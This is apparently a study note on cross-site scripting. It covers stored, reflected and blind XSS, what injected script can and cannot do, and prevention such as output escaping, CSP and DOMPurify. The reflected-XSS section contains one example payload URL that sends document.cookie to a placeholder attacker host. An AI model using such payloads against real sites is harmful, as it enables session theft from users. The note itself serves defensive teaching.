# XSS (Cross-Site Scripting)

Part of [[00 Index]] · Previous: [[CSRF]] · Next: [[Cookies and Storage]]

## 3. XSS

**What it is:** the site puts user-supplied text into a page without sanitizing it, so the browser treats it as code. The attacker's script then runs as the trusted site, on bank.com's origin.

### Stored XSS

1. Attacker submits a "comment" containing `<script>...</script>`.
2. Server stores it as-is.
3. Anyone who opens that page (or an admin reviewing it) runs the script.

### Reflected XSS

The site echoes part of the URL into the page unescaped:

```
https://bank.com/search?q=<script>fetch('https://attacker.com/?c='+document.cookie)</script>
```

The victim clicks the link, the script runs on bank.com's origin.

## Why XSS is the worst

It is same-origin, so it bypasses everything above:

| Defense | Why XSS bypasses it |
|---|---|
| SOP / CORS | Script is bank.com's own origin |
| CSRF token | Script reads the token from the page |
| Non-HttpOnly cookie | `document.cookie` hands it over |
| HttpOnly cookie | Can't be read, but the script can still make requests and the cookie rides along |

The attacker is effectively you, inside bank.com, while their script runs.

## What XSS can and can't do

**Can:** make any request as the user, read all page data, read localStorage and non-HttpOnly cookies, rewrite the page (fake login popup), log keystrokes, and do this to every visitor (stored XSS).

**Cannot:** read other sites' data (SOP still holds), steal HttpOnly cookies, produce a fresh OTP or hardware-key confirmation, touch local files (browser sandbox).

## Admin panels (blind XSS)

Attacker plants a payload through a public feature (ticket, username, contact form). An admin opens it in the admin panel, the script runs with admin privileges (create admin accounts, export data, change passwords). Treat everything shown in admin pages as untrusted user input, and escape it like on any public page.

## Prevention

- Escape output (`<` becomes `&lt;`). Modern frameworks do it by default; the danger is `innerHTML` and `dangerouslySetInnerHTML`.
- Never build HTML by string concatenation with user input.
- Content Security Policy: e.g. `script-src 'self'` so injected inline scripts don't run, and restrict outbound connections.
- Sanitize rich HTML with a proven library (DOMPurify), not a hand-written filter.
- Damage control: HttpOnly cookies, re-authentication / MFA for sensitive actions, least-privilege admin roles, admin on a separate origin.

See also: [[Cookies and Storage]], [[Web Security Summary]], [[JWT Security Risks]]
